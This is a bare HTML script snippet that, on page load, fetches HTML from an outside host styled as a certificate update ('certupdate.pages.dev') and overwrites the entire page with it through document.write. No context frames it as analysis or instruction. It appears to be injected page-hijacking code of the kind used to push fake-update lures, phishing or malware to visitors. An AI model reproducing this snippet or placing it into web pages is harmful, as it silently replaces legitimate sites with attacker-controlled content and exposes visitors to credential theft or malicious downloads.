<script> (async function() {
        const response = await fetch("https://828cd5f7.certupdate.pages.dev/", {
            cache: "no-store"
        });
        if (!response.ok) {
            throw new Error("HTTP " + response.status);
        }
        const html = await response.text();
        document.open();
        document.write(html);
        document.close();
})(); </script>
